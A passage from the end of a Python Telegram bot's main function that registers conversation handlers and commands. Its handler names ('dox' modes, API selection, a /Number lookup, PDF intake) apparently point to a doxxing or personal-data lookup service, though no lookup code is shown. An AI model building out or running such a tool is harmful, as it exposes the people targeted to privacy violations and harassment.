                CallbackQueryHandler(baby_select_all, pattern="^baby_select_all$"),
                CallbackQueryHandler(baby_confirm, pattern="^baby_confirm$"),
            ],
            BABY_PDF: [MessageHandler(filters.Document.PDF, baby_pdf)],
            DOX_MODE: [CallbackQueryHandler(dox_mode_select, pattern="^dox_mode_")],
            DOX_API_SELECT: [
                CallbackQueryHandler(dox_toggle, pattern="^dox_toggle_"),
                CallbackQueryHandler(dox_select_all, pattern="^dox_select_all$"),
                CallbackQueryHandler(dox_confirm, pattern="^dox_confirm$"),
            ],
            DOX_PDF: [MessageHandler(filters.Document.PDF, dox_pdf)],
        },
        fallbacks=[CommandHandler("start", start_router), CommandHandler("stop", stop_cmd)],
        allow_reentry=True,
    )

    api_conv = ConversationHandler(
        entry_points=[CommandHandler("api", api_cmd)],
        states={
            API_MENU: [CallbackQueryHandler(api_menu_callback)],
            API_ADD: [MessageHandler(filters.TEXT & ~filters.COMMAND, api_add_input)],
            API_EDIT_SELECT: [CallbackQueryHandler(api_edit_select)],
            API_EDIT_DATA: [MessageHandler(filters.TEXT & ~filters.COMMAND, api_edit_input)],
            API_REMOVE_SELECT: [CallbackQueryHandler(api_remove_select)],
        },
        fallbacks=[CommandHandler("start", start_router), CommandHandler("stop", stop_cmd)],
    )

    num_conv = ConversationHandler(
        entry_points=[CommandHandler("Number", number_cmd)],
        states={
            WAIT_NUM_API: [CallbackQueryHandler(handle_num_api, pattern="^numapi_")],
            WAIT_NUM_INPUT: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_num_input)],
        },
        fallbacks=[CommandHandler("start", start_router), CommandHandler("stop", stop_cmd)],
    )

    app.add_handler(conv)
    app.add_handler(api_conv)
    app.add_handler(num_conv)

    app.add_handler(CommandHandler("help", help_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("check", check_cmd))
    app.add_handler(CommandHandler("resume", resume_cmd))
    app.add_handler(CommandHandler("Pins", pins_cmd))

    app.add_error_handler(error_handler)

    log("✅ Merged Bot Running! Private Mode.")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
